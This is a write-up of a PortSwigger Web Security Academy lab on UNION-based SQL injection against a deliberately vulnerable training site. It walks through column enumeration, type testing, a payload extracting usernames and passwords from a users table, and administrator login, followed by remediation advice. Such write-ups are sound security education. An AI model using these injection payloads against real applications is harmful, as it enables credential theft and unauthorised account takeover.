# Lab 09: SQL Injection UNION Attack — Retrieving Data from Other Tables

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Vulnerability | SQL Injection |
| Difficulty | Practitioner |
| Attack Technique | UNION-based SQL Injection |
| Tool | Burp Suite Community Edition |
| Database Table | users |
| Lab Status | Solved |
| Lab URL | https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables |

---

## 1. Objective

The objective of this lab was to exploit a SQL injection vulnerability in the product category filter to retrieve information from another database table.

The lab provided information about the database structure:

- Table name: `users`
- First column: `username`
- Second column: `password`

The ultimate objective was to retrieve the administrator's credentials and authenticate as the administrator.

## 2. Vulnerability Concept

UNION-based SQL injection allows an attacker to combine the results of an injected SELECT statement with the results of the application's original SQL query.

This technique can be used to retrieve information from database tables that are not normally displayed by the application.

For successful UNION-based SQL injection:

1. Both SELECT statements must return the same number of columns.
2. Corresponding columns must have compatible data types.

In this lab, the vulnerable parameter was:

```http
GET /filter?category=Gifts
```

I used the `category` parameter as the injection point.

## 3. Methodology and Exploitation

### Step 1: Determine the Number of Columns

I first needed to determine how many columns the original SQL query returned.

I used the following payload:

```sql
' ORDER BY 2--
```

This confirmed that the original query returned two columns, based on my column enumeration tests.

I then verified the UNION query structure using:

```sql
' UNION SELECT NULL,NULL--
```

**Conclusion:**

The original query returned two columns. Therefore, every injected UNION SELECT statement needed to return exactly two columns.

### Step 2: Identify Columns with Compatible Data Types

After determining the number of columns, I tested whether each column could accept string values.

**Test 1 — First column**

Payload:

```sql
' UNION SELECT 'abc',NULL--
```

Result:

```http
HTTP/2 200 OK
```

**Test 2 — Second column**

Payload:

```sql
' UNION SELECT NULL,'abc'--
```

Result:

```http
HTTP/2 200 OK
```

**Observation:**

Both tests returned HTTP 200 OK.

This demonstrated that both column positions accepted string values.

**Conclusion:**

Both columns were suitable for retrieving string-based information, including usernames and passwords.

### Step 3: Retrieve Data from the Users Table

The lab provided the database table and column names.

I used the following payload:

```sql
' UNION SELECT username,password FROM users--
```

This instructed the database to retrieve the username and password values from the `users` table.

The modified HTTP request was:

```http
GET /filter?category=Gifts' UNION SELECT username,password FROM users-- HTTP/2
```

**HTTP response:**

```http
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
```

The response displayed records from the `users` table.

The extracted records included:

- `carlos`
- `wiener`
- `administrator`

The administrator's password was also exposed in the response.

For security and portfolio hygiene, all extracted password values have been deliberately redacted from this report.

**Observation:**

The application displayed database records from the `users` table alongside its normal product information.

**Conclusion:**

The UNION injection successfully retrieved usernames and passwords from another database table.

### Step 4: Authenticate as Administrator

After retrieving the administrator's credentials, I navigated to the application's login page.

I entered the administrator credentials obtained from the SQL injection response.

The authentication was successful, and the browser displayed:

```text
Congratulations, you solved the lab!
```

**Final Result: SOLVED**

---

## 4. Payload Analysis

The successful payload was:

```sql
' UNION SELECT username,password FROM users--
```

| Component | Explanation |
|---|---|
| `'` | Closes the original string value. |
| `UNION` | Combines the original query results with the injected query results. |
| `SELECT` | Begins the injected SQL query. |
| `username` | Retrieves usernames from the users table. |
| `password` | Retrieves passwords from the users table. |
| `FROM users` | Specifies the database table containing the requested information. |
| `--` | Comments out the remaining part of the original SQL statement. |

### Why This Payload Worked

The original query returned two columns.

The injected query also returned two columns:

1. `username`
2. `password`

Both columns accepted string values, as established during the previous testing stage.

Consequently, the database accepted the UNION query and returned the requested records.

---

## 5. HTTP Response Analysis

The server returned:

```http
HTTP/2 200 OK
```

The response contained a table displaying usernames and their corresponding password values.

The administrator record confirmed that sensitive authentication information could be retrieved through the vulnerable parameter.

### Important Security Observation

The HTTP 200 response alone did not establish that the lab was solved.

The actual completion was verified after using the extracted administrator credentials to authenticate successfully.

This distinction is important when documenting exploitation results: a successful SQL injection response and successful authentication are separate stages.

---

## 6. Burp Suite Workflow

The following workflow was used:

1. Opened the PortSwigger lab.
2. Navigated to the Gifts category.
3. Intercepted the HTTP request using Burp Proxy.
4. Sent the request to Repeater.
5. Determined the number of columns.
6. Tested both columns for string compatibility.
7. Injected the UNION query to retrieve data from the `users` table.
8. Examined the HTTP response.
9. Identified the administrator credentials.
10. Opened the login page.
11. Authenticated as administrator.
12. Verified successful lab completion.

---

## 7. Security Impact

This vulnerability demonstrates how UNION-based SQL injection can expose sensitive information stored in database tables.

Potential consequences include:

- Exposure of usernames and passwords.
- Unauthorised access to user accounts.
- Administrator account compromise.
- Exposure of confidential application data.
- Privilege escalation through compromised accounts.
- Potential compromise of the entire application, depending on database privileges and application architecture.

The ability to retrieve administrator credentials significantly increases the potential impact of this vulnerability.

## 8. Root Cause

The underlying vulnerability is unsafe handling of user-controlled input in SQL queries.

When an application directly incorporates untrusted input into SQL statements, an attacker may be able to modify the intended query structure and retrieve information from other database tables.

## 9. Remediation

Developers should implement the following security controls:

1. **Parameterized queries:** Use prepared statements to prevent user input from modifying SQL query structure.
2. **Input validation:** Validate user input according to expected formats and application requirements.
3. **Least privilege:** Restrict database accounts to the minimum permissions necessary.
4. **Secure password storage:** Store passwords using strong, salted password-hashing algorithms such as Argon2id, bcrypt, or scrypt.
5. **Secure error handling:** Avoid exposing database errors and internal implementation details.
6. **Security testing:** Include SQL injection testing in application security assessments.

---

## 10. Lessons Learned

Through this lab, I learned how to:

- Determine the number of columns returned by an SQL query.
- Identify columns that accept string values.
- Construct UNION SELECT statements to retrieve information from other tables.
- Retrieve usernames and passwords from a known database table.
- Analyse HTTP responses to identify exposed database records.
- Demonstrate the impact of SQL injection through administrator authentication.
- Distinguish between successful data extraction and final lab completion.

### Key Takeaway

UNION-based SQL injection can become significantly more dangerous when an attacker knows the structure of other database tables.

By combining column enumeration, data type identification, and knowledge of database table structures, an attacker may retrieve sensitive authentication information and compromise privileged accounts.

---

## 11. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger: UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [PortSwigger: SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

---

**Final Status: SOLVED**
